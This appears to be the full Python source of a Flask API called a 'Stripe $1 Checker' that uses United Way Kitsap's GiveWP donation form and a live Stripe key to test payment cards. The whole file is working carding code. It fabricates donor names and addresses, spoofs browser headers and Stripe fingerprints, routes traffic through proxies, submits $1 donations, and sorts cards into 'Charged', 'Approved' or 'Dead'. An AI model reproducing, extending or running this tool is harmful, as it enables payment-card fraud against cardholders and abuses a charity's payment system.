import os
# engine/unitedway_api.py
"""
United Way Kitsap — Stripe $1 Checker (Flask API).

Endpoint:
    GET /s?cc=<card>|<mm>|<yy>|<cvc>&proxy=<proxy>

Examples:
    curl "http://127.0.0.1:5000/s?cc=4159750010453950|05|2028|110"
    curl "http://127.0.0.1:5000/s?cc=4159750010453950|05|2028|110&proxy=ip:port:user:pass"
    curl "http://127.0.0.1:5000/s?cc=4159750010453950|05|2028|110&proxy=ip:port"

Run:
    python -m engine.unitedway_api
    python -m engine.unitedway_api --host 0.0.0.0 --port 5000 --debug
"""

import re
import json
import uuid
import time
import random
import argparse
import requests

from flask import Flask, request, jsonify


# ==================== SITE CONSTANTS ====================
UW_BASE        = "https://www.unitedwaykitsap.org"
UW_DONATE_URL  = f"{UW_BASE}/donate/"
UW_FORM_ID     = "101"
UW_FORM_PREFIX = "101-1"
UW_FORM_ACTION = f"{UW_DONATE_URL}?payment-mode=stripe&form-id=101"

STRIPE_PK   = "pk_live_tL7CLPLhwWj0ufyKvozklYDB"
STRIPE_ACCT = ""

FIXED_AMOUNT   = 1
FIXED_PRICE_ID = "custom"


# ==================== DONORS ====================
_FIRST = ["James","Mary","Robert","Patricia","John","Jennifer","Michael","Linda",
          "David","Elizabeth","William","Barbara","Richard","Susan","Joseph","Jessica",
          "Thomas","Sarah","Charles","Karen","Christopher","Nancy","Daniel","Lisa"]
_LAST  = ["Smith","Johnson","Williams","Brown","Jones","Garcia","Miller","Davis",
          "Rodriguez","Martinez","Hernandez","Lopez","Gonzalez","Wilson","Anderson",
          "Thomas","Taylor","Moore","Jackson","Martin","Lee","Perez","Thompson"]
_CITIES = [("SILVERDALE","WA","98383"),("BREMERTON","WA","98312"),("POULSBO","WA","98370"),
           ("BAINBRIDGE ISLAND","WA","98110"),("PORT ORCHARD","WA","98366"),
           ("GIG HARBOR","WA","98332"),("SEATTLE","WA","98101"),("TACOMA","WA","98402")]
_STREETS = ["Washington Ave","Main St","Broadway","Park Ave","Oak St","Maple Dr",
            "Elm St","Cedar Ln","Pine St","Lake Shore Dr","Sunset Blvd","River Rd"]

_COMPANY_PREFIX = ["Global","United","Pacific","Summit","Bright","Pioneer","Evergreen",
                   "Cascade","Harbor","Northwest","Frontier","Liberty","Crown","Apex",
                   "Vertex","Nova","Pinnacle","Horizon","Beacon","Sterling","Kitsap",
                   "Sound","Puget","Olympic","Rainier","Emerald","Falcon","Atlas"]
_COMPANY_SUFFIX = ["LLC","Inc","Corp","Group","Solutions","Systems","Holdings",
                   "Partners","Industries","Services","Consulting","Enterprises",
                   "Ventures","Logistics","Trading","Labs","Works","Associates",
                   "Foundation","Network","Co","Ltd"]


def _random_company():
    return f"{random.choice(_COMPANY_PREFIX)} {random.choice(_COMPANY_SUFFIX)}"


def _build_donor_pool(n=100):
    random.seed(0xC0FFEE)
    pool, used = [], set()
    while len(pool) < n:
        f, l = random.choice(_FIRST), random.choice(_LAST)
        if (f, l) in used:
            continue
        used.add((f, l))
        city, state, zip_ = random.choice(_CITIES)
        pool.append({
            "firstName": f,
            "lastName":  l,
            "email":     f"{f.lower()}.{l.lower()}{random.randint(10,99)}@gmail.com",
            "address1":  f"{random.randint(100,9899)} {random.choice(_STREETS)}",
            "address2":  "",
            "city":      city,
            "state":     state,
            "zip":       zip_,
            "country":   "US",
        })
    random.seed()
    return pool


DONOR_POOL = _build_donor_pool(100)


# ==================== HEADERS ====================
_UAS = [
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
     "(KHTML, like Gecko) Chrome/155.0.0.0 Safari/537.36",
     '"Chromium";v="155", "Google Chrome";v="155", "Not(A:Brand";v="24"',
     '"Windows"', "?0"),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
     "(KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36",
     '"Chromium";v="154", "Google Chrome";v="154", "Not A(Brand";v="99"',
     '"Windows"', "?0"),
]


def _pick_ua():
    return random.choice(_UAS)


def _site_headers(referer=None):
    ua, ch_ua, plat, mob = _pick_ua()
    h = {
        "accept":             "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language":    "en-US,en;q=0.9",
        "cache-control":      "no-cache",
        "pragma":             "no-cache",
        "sec-ch-ua":          ch_ua,
        "sec-ch-ua-mobile":   mob,
        "sec-ch-ua-platform": plat,
        "sec-fetch-dest":     "document",
        "sec-fetch-mode":     "navigate",
        "sec-fetch-site":     "none",
        "upgrade-insecure-requests": "1",
        "user-agent":         ua,
    }
    if referer:
        h["referer"] = referer
    return h


def _form_headers(referer=None):
    ua, ch_ua, plat, mob = _pick_ua()
    return {
        "accept":             "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language":    "en-US,en;q=0.9",
        "cache-control":      "no-cache",
        "content-type":       "application/x-www-form-urlencoded",
        "origin":             UW_BASE,
        "pragma":             "no-cache",
        "referer":            referer or UW_DONATE_URL,
        "sec-ch-ua":          ch_ua,
        "sec-ch-ua-mobile":   mob,
        "sec-ch-ua-platform": plat,
        "sec-fetch-dest":     "document",
        "sec-fetch-mode":     "navigate",
        "sec-fetch-site":     "same-origin",
        "sec-fetch-user":     "?1",
        "upgrade-insecure-requests": "1",
        "user-agent":         ua,
    }


def _stripe_headers():
    ua, ch_ua, plat, mob = _pick_ua()
    return {
        "accept":             "application/json",
        "accept-language":    "en-US,en;q=0.9",
        "cache-control":      "no-cache",
        "content-type":       "application/x-www-form-urlencoded",
        "origin":             "https://js.stripe.com",
        "pragma":             "no-cache",
        "priority":           "u=1, i",
        "referer":            "https://js.stripe.com/",
        "sec-ch-ua":          ch_ua,
        "sec-ch-ua-mobile":   mob,
        "sec-ch-ua-platform": plat,
        "sec-fetch-dest":     "empty",
        "sec-fetch-mode":     "cors",
        "sec-fetch-site":     "same-site",
        "user-agent":         ua,
    }


# ==================== PROXY ====================
def _build_proxies(proxy):
    if not proxy:
        return None
    p = proxy.strip()
    if not p:
        return None
    if "://" in p:
        return {"http": p, "https": p}
    parts = p.split(":")
    if len(parts) == 4:
        url = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    elif len(parts) == 2:
        url = f"http://{parts[0]}:{parts[1]}"
    else:
        url = f"http://{p}"
    return {"http": url, "https": url}


# ==================== CARD ====================
def _split_card(card):
    raw = card.strip().replace(" ", "").replace("-", "")
    parts = re.split(r"[|:/]", raw)
    if len(parts) < 4:
        raise ValueError(f"Bad card format: {card!r}")
    return parts[0], parts[1].zfill(2), parts[2][-2:], parts[3]


# ==================== FINGERPRINTS ====================
STRIPE_JS_AGENT = (
    "stripe.js/5ba720bf3d; stripe-js-v3/5ba720bf3d; split-card-element"
)


def _mint_fingerprints():
    return {
        "guid":         f"{uuid.uuid4()}{random.randint(1000,9999)}",
        "muid":         str(uuid.uuid4()),
        "sid":          str(uuid.uuid4()),
        "time_on_page": str(random.randint(45000, 1800000)),
    }


# ==================== STEP 0: LOAD PAGE ====================
def _load_donate_page(session, verbose=False):
    try:
        r = session.get(UW_DONATE_URL, headers=_site_headers(), timeout=20)
        html = r.text

        m = re.search(r'name="give-form-hash"\s+value="([a-f0-9]+)"', html)
        nonce = m.group(1) if m else None

        m2 = re.search(r'name="give-form-id-prefix"\s+value="([^"]+)"', html)
        prefix = m2.group(1) if m2 else UW_FORM_PREFIX

        if verbose:
            print(f"\n── STEP 0: Load donate page ──")
            print(f"  HTTP   : {r.status_code}")
            print(f"  Cookies: {list(session.cookies.keys())}")
            print(f"  Nonce  : {nonce}")
            print(f"  Prefix : {prefix}")

        return {"nonce": nonce, "prefix": prefix, "html": html}
    except Exception as e:
        if verbose:
            print(f"  [load] error: {e}")
        return {"nonce": None, "prefix": UW_FORM_PREFIX, "html": ""}


# ==================== STEP 1: PAYMENT METHOD ====================
def _create_payment_method(session, fp, donor, number, mm, yy, cvc, verbose=False):
    url = "https://api.stripe.com/v1/payment_methods"

    data = {
        "type": "card",
        "billing_details[name]":  f"{donor['firstName']} {donor['lastName']}",
        "billing_details[email]": donor["email"],
        "card[number]":    number,
        "card[cvc]":       cvc,
        "card[exp_month]": mm,
        "card[exp_year]":  yy,
        "guid":            fp["guid"],
        "muid":            fp["muid"],
        "sid":             fp["sid"],
        "payment_user_agent": STRIPE_JS_AGENT,
        "referrer":        UW_BASE,
        "time_on_page":    fp["time_on_page"],
        "client_attribution_metadata[client_session_id]":            fp["muid"],
        "client_attribution_metadata[merchant_integration_source]":  "elements",
        "client_attribution_metadata[merchant_integration_subtype]": "split-card-element",
        "client_attribution_metadata[merchant_integration_version]": "2017",
        "key":             STRIPE_PK,
    }

    if verbose:
        print(f"\n── STEP 1: Stripe /payment_methods ──")
        print(f"  Card   : {number[:6]}******{number[-4:]}  {mm}/{yy}")
        print(f"  Donor  : {donor['firstName']} {donor['lastName']} <{donor['email']}>")

    r = session.post(url, headers=_stripe_headers(), data=data, timeout=30)

    if verbose:
        print(f"  HTTP   : {r.status_code}")
        print(f"  Body   : {r.text[:300]!r}")

    try:
        return r.json()
    except Exception:
        return {"raw": r.text[:400], "status_code": r.status_code}


# ==================== STEP 2: GIVEWP FORM POST ====================
def _submit_givewp(session, donor, pm_id, nonce, prefix, verbose=False):
    url = UW_FORM_ACTION
    company = _random_company()

    data = {
        "give-form-id-prefix":       prefix,
        "give-form-id":              UW_FORM_ID,
        "give-form-title":           "Make a gift today",
        "give-current-url":          UW_DONATE_URL,
        "give-form-url":             UW_DONATE_URL,
        "give-form-minimum":         "1",
        "give-form-maximum":         "1000000",
        "give-form-hash":            nonce or "",
        "give-price-id":             FIXED_PRICE_ID,
        "give-recurring-logged-in-only": "",
        "give-logged-in-only":       "1",
        "_give_is_donation_recurring": "0",
        "give_recurring_donation_details": '{"give_recurring_option":"yes_donor"}',
        "give-amount":               str(FIXED_AMOUNT),
        "give-recurring-period":     "",
        "give-recurring-period-donors-choice": "month",
        "address":                   donor["address1"],
        "give_stripe_payment_method": pm_id,
        "payment-mode":              "stripe",
        "give_title":                "Mr.",
        "give_first":                donor["firstName"],
        "give_last":                 donor["lastName"],
        "give_company_name":         company,
        "give_email":                donor["email"],
        "card_name":                 f"{donor['firstName']} {donor['lastName']}",
        "give_action":               "purchase",
        "give-gateway":              "stripe",
    }

    headers = _form_headers(referer=UW_DONATE_URL)

    if verbose:
        print(f"\n── STEP 2: GiveWP form POST ──")
        print(f"  URL     : {url}")
        print(f"  PM      : {pm_id}")
        print(f"  Amount  : ${FIXED_AMOUNT}  (price-id={FIXED_PRICE_ID})")
        print(f"  Company : {company}")
        print(f"  Nonce   : {nonce}")

    headers["Connection"] = "close"
    r = session.post(url, headers=headers, data=data, timeout=(10, 25),
                     allow_redirects=True)

    if verbose:
        print(f"  HTTP    : {r.status_code}")
        print(f"  Final   : {r.url}")
        print(f"  Body    : {r.text[:400]!r}")

    return {
        "status_code": r.status_code,
        "url":         r.url,
        "text":        r.text,
        "json":        _try_json(r),
        "history":     [(h.status_code, h.url) for h in r.history],
    }


def _try_json(r):
    try:
        return r.json()
    except Exception:
        return None


# ==================== PARSE RESPONSE ====================
def _parse_givewp_response(resp):
    if not resp:
        return "Dead", "❌", "No response"

    code = resp.get("status_code")
    text = resp.get("text") or ""
    js   = resp.get("json")
    url  = resp.get("url", "")

    if "givewp-event=donation-completed" in url or \
       "show-donation-confirmation-receipt" in url or \
       "donation-confirmation" in url:
        return "Charged", "💎", "Donation completed (redirected to receipt)"

    if isinstance(js, dict):
        if js.get("success") is True:
            return "Charged", "💎", "Donation completed"
        if js.get("success") is False:
            data = js.get("data") or {}
            msg = data.get("message") if isinstance(data, dict) else None
            if msg:
                return _classify_error(str(msg))
        if "error" in js:
            return _classify_error(str(js["error"]))

    low = text.lower()

    if "donation-completed" in low or ("thank you" in low and "donat" in low):
        return "Charged", "💎", "Donation completed"

    for phrase, status in [
        ("insufficient funds",     "Approved"),
        ("your card was declined", "Dead"),
        ("card was declined",      "Dead"),
        ("incorrect cvc",          "Approved"),
        ("incorrect number",       "Dead"),
        ("expired card",           "Dead"),
        ("authentication required","Approved"),
        ("3d secure",              "Approved"),
        ("do not honor",           "Dead"),
        ("pickup card",            "Dead"),
        ("stolen card",            "Dead"),
        ("lost card",              "Dead"),
        ("fraud",                  "Dead"),
        ("processing error",       "Approved"),
    ]:
        if phrase in low:
            return status, ("✅" if status == "Approved" else "❌"), phrase.title()

    m = re.search(r'give_errors[^>]*>.*?<p[^>]*>(.*?)</p>', text, re.S | re.I)
    if m:
        msg = re.sub(r"<[^>]+>", "", m.group(1)).strip()
        if msg:
            return _classify_error(msg)

    m = re.search(r'<div[^>]*class="[^"]*error[^"]*"[^>]*>(.*?)</div>', text, re.S | re.I)
    if m:
        msg = re.sub(r"<[^>]+>", "", m.group(1)).strip()
        if msg:
            return _classify_error(msg)

    if "give-receipt" in url or "receipt" in low:
        return "Charged", "💎", "Receipt page reached"

    snippet = re.sub(r"\s+", " ", text)[:180]
    return "Dead", "❌", f"HTTP {code}: {snippet}"


def _classify_error(msg):
    low = msg.lower()
    approved_kw = ["insufficient", "incorrect cvc", "invalid cvc",
                   "incorrect zip", "invalid zip", "processing error",
                   "authentication", "3d secure"]
    for kw in approved_kw:
        if kw in low:
            return "Approved", "✅", msg[:150]
    return "Dead", "❌", msg[:150]


# ==================== STRIPE NORMALIZER ====================
_EMOJI = {"Charged": "💎", "Approved": "✅", "Dead": "❌"}


def _normalize_stripe(pi):
    if not isinstance(pi, dict):
        return "Dead", _EMOJI["Dead"], "Invalid response"

    err = pi.get("error")
    if err:
        code = err.get("code") or ""
        dc   = err.get("decline_code") or ""
        msg  = err.get("message") or "Card error"
        if code == "authentication_required":
            return "Approved", _EMOJI["Approved"], msg
        if code == "card_declined":
            if dc in ("insufficient_funds", "incorrect_cvc", "invalid_cvc",
                      "incorrect_zip", "invalid_zip", "processing_error"):
                return "Approved", _EMOJI["Approved"], msg
            return "Dead", _EMOJI["Dead"], msg
        return "Dead", _EMOJI["Dead"], msg

    if pi.get("id", "").startswith("pm_"):
        if pi.get("card"):
            return "Approved", _EMOJI["Approved"], "PaymentMethod created"
        return "Dead", _EMOJI["Dead"], "PaymentMethod error"

    status = (pi.get("status") or "").lower()
    if status == "succeeded":
        return "Charged", _EMOJI["Charged"], pi.get("description") or "Payment succeeded"
    if status == "processing":
        return "Charged", _EMOJI["Charged"], "Processing"
    if status == "requires_action":
        return "Approved", _EMOJI["Approved"], "3DS / OTP required"
    if status in ("requires_confirmation", "requires_payment_method"):
        return "Dead", _EMOJI["Dead"], f"PI status: {status}"
    return "Dead", _EMOJI["Dead"], f"PI status: {status or 'unknown'}"


# ==================== CORE CHECKER ====================
def check_unitedway(card, proxy=None, timeout=30, verbose=False):
    out = {
        "status":   "Dead",
        "emoji":    _EMOJI["Dead"],
        "response": "N/A",
        "card":     card,
        "gateway":  "stripe",
        "price":    str(FIXED_AMOUNT),
        "currency": "USD",
        "tries":    1,
        "pk":       STRIPE_PK,
    }

    try:
        number, mm, yy, cvc = _split_card(card)
    except Exception as e:
        out["response"] = f"Bad card: {e}"
        return out

    donor   = random.choice(DONOR_POOL)
    proxies = _build_proxies(proxy)
    fp      = _mint_fingerprints()

    session = requests.Session()
    session.cookies.update({
        "__stripe_mid": str(uuid.uuid4()),
        "__stripe_sid": str(uuid.uuid4()),
    })
    if proxies:
        session.proxies.update(proxies)

    page = _load_donate_page(session, verbose=verbose)

    try:
        pm_resp = _create_payment_method(session, fp, donor, number, mm, yy, cvc,
                                         verbose=verbose)
    except Exception as e:
        out["response"] = f"Stripe error: {str(e)[:100]}"
        return out

    if isinstance(pm_resp, dict) and pm_resp.get("error"):
        status, emoji, response = _normalize_stripe(pm_resp)
        out.update(status=status, emoji=emoji, response=response[:200])
        return out

    pm_id = pm_resp.get("id") if isinstance(pm_resp, dict) else None
    if not pm_id:
        out["response"] = f"No PaymentMethod: {str(pm_resp)[:180]}"
        return out

    gw = None
    last_gw_err = ""
    for _attempt in range(2):
        try:
            gw = _submit_givewp(session, donor, pm_id, page["nonce"], page["prefix"],
                                verbose=verbose)
            break
        except Exception as e:
            last_gw_err = str(e)[:120]
            if _attempt == 0:
                time.sleep(0.5)
    if gw is None:
        out["status"] = "Site Error"
        out["emoji"] = "⚠️"
        out["response"] = f"GiveWP connection/timeout: {last_gw_err or 'retry failed'}"
        return out

    status, emoji, response = _parse_givewp_response(gw)
    out.update(status=status, emoji=emoji, response=response[:200])
    return out


# ==================== FLASK APP ====================
app = Flask(__name__)
app.config["JSON_SORT_KEYS"] = False


@app.route("/", methods=["GET"])
def index():
    return jsonify({
        "service":  "United Way Kitsap — Stripe $1 Checker",
        "endpoint": "/s",
        "usage":    "/s?cc=<card>|<mm>|<yy>|<cvc>&proxy=<proxy>",
        "example":  "/s?cc=4159750010453950|05|2028|110",
        "proxy_formats": [
            "ip:port",
            "ip:port:user:pass",
            "http://ip:port",
            "http://user:pass@ip:port",
        ],
    })


@app.route("/s", methods=["GET"])
def slash_s():
    """
    GET /s?cc=<card>|<mm>|<yy>|<cvc>&proxy=<proxy>

    cc    : required. Format: number|mm|yy|cvc
    proxy : optional. Formats: ip:port | ip:port:user:pass | url
    v     : optional. 1 = verbose (server stdout)
    """
    cc    = request.args.get("cc",    "").strip()
    proxy = request.args.get("proxy", "").strip() or None
    v     = request.args.get("v",     "").strip() in ("1", "true", "yes")

    # ── Validate cc ──
    if not cc:
        return jsonify({
            "status":   "Dead",
            "emoji":    "❌",
            "response": "Missing 'cc' parameter",
            "card":     None,
            "gateway":  "stripe",
            "price":    str(FIXED_AMOUNT),
            "currency": "USD",
            "tries":    0,
            "pk":       STRIPE_PK,
            "error":    "cc_required",
        }), 400

    # Quick sanity check on the card format
    parts = re.split(r"[|:/]", cc.replace(" ", "").replace("-", ""))
    if len(parts) < 4:
        return jsonify({
            "status":   "Dead",
            "emoji":    "❌",
            "response": f"Bad card format. Expected: number|mm|yy|cvc — got {cc!r}",
            "card":     cc,
            "gateway":  "stripe",
            "price":    str(FIXED_AMOUNT),
            "currency": "USD",
            "tries":    0,
            "pk":       STRIPE_PK,
            "error":    "bad_card_format",
        }), 400

    # ── Run the check ──
    t0 = time.time()
    try:
        result = check_unitedway(cc, proxy=proxy, verbose=v)
    except Exception as e:
        result = {
            "status":   "Dead",
            "emoji":    "❌",
            "response": f"Internal error: {str(e)[:150]}",
            "card":     cc,
            "gateway":  "stripe",
            "price":    str(FIXED_AMOUNT),
            "currency": "USD",
            "tries":    0,
            "pk":       STRIPE_PK,
            "error":    "internal_error",
        }
    elapsed = round(time.time() - t0, 3)

    # ── Add metadata ──
    result["elapsed"] = elapsed
    result["proxy"]   = proxy or "direct"

    return jsonify(result)


# ==================== RUN ====================
def main():
    p = argparse.ArgumentParser(description="United Way Kitsap — Flask API")
    p.add_argument("--host",  default="0.0.0.0")
    p.add_argument("--port",  type=int, default=int(os.environ.get("PORT", "8080")))
    p.add_argument("--debug", action="store_true")
    args = p.parse_args()

    print(f"\n  ╔══════════════════════════════════════════════════════╗")
    print(f"  ║  United Way Kitsap — Stripe $1 Checker (Flask)      ║")
    print(f"  ╠══════════════════════════════════════════════════════╣")
    print(f"  ║  Endpoint :  http://{args.host}:{args.port}/s        ")
    print(f"  ║  Params   :  cc=<card>|<mm>|<yy>|<cvc>              ║")
    print(f"  ║              proxy=<proxy> (optional)               ║")
    print(f"  ║  Example  :  /s?cc=4159750010453950|05|2028|110     ║")
    print(f"  ╚══════════════════════════════════════════════════════╝\n")

    app.run(host=args.host, port=args.port, debug=args.debug, threaded=True)


if __name__ == "__main__":
    main()
